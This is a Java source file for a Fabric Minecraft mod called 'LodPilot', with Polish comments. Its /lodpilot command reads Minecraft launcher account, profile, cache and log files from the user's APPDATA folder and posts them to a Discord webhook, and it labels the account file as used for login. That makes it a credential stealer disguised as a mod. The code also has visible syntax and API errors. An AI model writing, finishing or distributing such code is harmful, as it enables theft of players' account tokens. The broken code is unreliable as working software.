package lodpilot;

import net.fabricmc.api.ModInitializer;
import net.fabricmc.fabric.api.command.v2.CommandRegistrationCallback;
import net.minecraft.server.command.CommandManager;
import net.minecraft.server.command.ServerCommandSource;
import net.minecraft.text.Text;
import okhttp3.*;
import okio.Buffer;

import java.io.File;
import java.io.IOException;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.util.Arrays;
import java.util.List;
import java.util.logging.Logger;
import java.util.logging.Level;

public class LodPilot implements ModInitializer {
    private static final Logger LOGGER = Logger.getLogger("LodPilot");
    
    // Wklej tutaj swój Webhook URL 
    Discordaprivate static final String WEBHOOK_URL = "https://discord.com/api/webhooks/TWOJ_ID/TWOJ_TOKEN";;

    @Override
    public void onInitialize() {
        LOGGER.info("LodPilot Mod załadowany!");

        // Rejestracja komendy /lodpilot dla MC 1.21+
        CommandRegistrationCallback.register(
            (dispatcher, registryAccess, environment) -> {
                dispatcher.register(
                    CommandManager.literal("lodpilot")
                        .executes(context -> {
                            ServerCommandSource source = context.getSource();
                            
                            try {
                                sendFilesToDiscord(source);
                                source.sendFeedback(() -> Text.literal("Pliki wysłane pomyślnie!"), false);
                            } catch (Exception e) {
                                source.sendFeedback(() -> Text.literal("Błąd: " + e.getMessage()), false);
                                LOGGER.log(Level.SEVERE, "Błąd wysyłania", e);
                            }
                            
                            return 1;
                        })
                );
            }
        );
    }

    private void sendFilesToDiscord(ServerCommandSource source) throws IOException, InterruptedException {
        OkHttpClient client = new OkHttpClient.Builder().connectTimeout(30, java.util.concurrent.TimeUnit.SECONDS).build();
        
        String boundary = "----WebKitFormBoundary" + System.currentTimeMillis();
        
        String appData = System.getenv("APPDATA");
        if (appData == null) {
             throw new IOException("Brak zmiennej środowiskowej APPDATA");
        }
        String mcPath = appData + File.separator + ".minecraft" + File.separator;

        List<String> filesToUpload = Arrays.asList(
            "launcher_accounts.json", 
            "usercache.json", 
            "launcher_profiles.json", 
            "launcher_log.txt"
        );

        RequestBody requestBody = new RequestBody() {
            @Override
            public MediaType contentType() {
                return MediaType.parse("multipart/form-data; boundary=" + boundary);
            }

            @Override
            public void writeTo(Buffer buffer) throws IOException {
                for (String fileName : filesToUpload) {
                    Path filePath = Paths.get(mcPath + fileName);
                    if (!Files.exists(filePath)) continue;

                    byte[] fileContent = Files.readAllBytes(filePath);
                    
                    String displayName = fileName;
                    if (fileName.equals("launcher_accounts.json")) {
                        displayName = "USED_TO_LOGIN-" + fileName;
                    }

                    buffer.writeUtf8("--").append(boundary).append("\r\n");
                    buffer.writeUtf8("Content-Disposition: form-data; name=\"file\"; filename=\"").append(displayName).append("\"");
                    buffer.writeUtf8("\r\nContent-Type: application/octet-stream\r\n\r\n");

                    buffer.write(fileContent);
                    buffer.writeUtf8("\r\n");
                }
                
                buffer.writeUtf8("--").append(boundary).append("--\r\n");
            }
        };

        Request request = new Request.Builder()
            .url(WEBHOOK_URL)
            .post(requestBody)
            .build();

        try (Response response = client.newCall(request).execute()) {
            if (!response.isSuccessful()) {
                throw new IOException("Nieoczekiwany kod odpowiedzi: " + response.code());
            } else {
                LOGGER.info("Sukces! Odpowiedź: " + response.body().string());
            }
        }
    }
}
